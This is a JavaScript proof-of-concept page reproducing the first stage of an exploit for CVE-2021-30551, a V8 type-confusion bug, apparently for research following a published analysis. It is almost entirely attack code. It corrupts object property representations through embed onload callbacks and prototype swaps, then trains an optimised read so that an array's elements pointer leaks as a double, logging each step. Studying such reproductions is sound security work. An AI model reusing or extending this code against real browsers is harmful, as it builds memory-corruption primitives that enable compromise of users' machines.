// CVE-2021-30551 stage-1 reproduction, following the Chinese analysis of the
// in-the-wild exploit (PwnTips 2022-04-30). The point of this page is the
// first primitive: with value_1 = a double and value_2 = an object array,
// the corrupted field is treated as a HeapNumber by an optimised
// `o.corrupted_prop` read, so the returned double's high word is the
// elements pointer of obj_arr.
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S1 ERR ' + m); return false; };

var buf = new ArrayBuffer(8);
var f64a = new Float64Array(buf);
var u64a = new BigUint64Array(buf);
var u32a = new Uint32Array(buf);
function ftou(f) { f64a[0] = f; return u64a[0]; }
function utof(u) { u64a[0] = u; return f64a[0]; }
function high32u(u) { u64a[0] = u; return u32a[1]; }
function low32u(u) { u64a[0] = u; return u32a[0]; }
function hex(x) { return x.toString(16); }

createCorruptedPair = (proto, value_1, value_2) => {
  setPropertyViaEmbed = (object, value, handler) => {
    const embed = document.createElement('embed');
    embed.onload = handler;
    embed.type = 'text/html';
    Object.setPrototypeOf(proto, embed);
    document.body.appendChild(embed);
    object.corrupted_prop = value;
    embed.remove();
  }
  const object_1 = { __proto__: proto };
  object_1.regular_prop = 1;
  setPropertyViaEmbed(object_1, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_1.corrupted_prop = value_1;
  });
  const object_2 = { __proto__: proto };
  object_2.regular_prop = 1;
  setPropertyViaEmbed(object_2, value_2, () => {
    Object.setPrototypeOf(proto, null);
    object_2.corrupted_prop = value_1;
    object_1.regular_prop = 1.1;
  });
  return [object_1, object_2];
}

double_arr = [1.1];
obj_arr = [double_arr, {}];

proto1 = {};
const [object_1, object_2] = createCorruptedPair(proto1, 1.1, obj_arr);
print('S1 pair-built');

try {
  print('S1 types t1=' + typeof object_1.corrupted_prop + ' t2=' + typeof object_2.corrupted_prop
        + ' isArr1=' + Array.isArray(object_1.corrupted_prop));
} catch (e) { print('S1 types threw ' + e.name); }

try {
  print('S1 direct-json1 ' + JSON.stringify(object_1.corrupted_prop));
} catch (e) { print('S1 direct-json threw ' + e.name); }

read_props_elems = (o) => { return o.corrupted_prop; };
for (let i = 0; i < 10000; ++i) read_props_elems(object_1);

try {
  var v = read_props_elems(object_2);
  print('S1 read2 typeof=' + typeof v + ' isArr=' + Array.isArray(v));
  var u = ftou(v);
  print('S1 read2 bits high=' + hex(high32u(u)) + ' low=' + hex(low32u(u)));
} catch (e) { print('S1 read2 threw ' + e.name + ' ' + e.message); }

try {
  var v1 = read_props_elems(object_1);
  var u1 = ftou(v1);
  print('S1 read1 bits high=' + hex(high32u(u1)) + ' low=' + hex(low32u(u1)));
} catch (e) { print('S1 read1 threw ' + e.name); }

// control: reading through the interpreter rather than the optimised function
try {
  var raw = object_2.corrupted_prop;
  print('S1 direct typeof=' + typeof raw + ' isArr=' + Array.isArray(raw));
} catch (e) { print('S1 direct threw ' + e.name); }

print('S1 done');
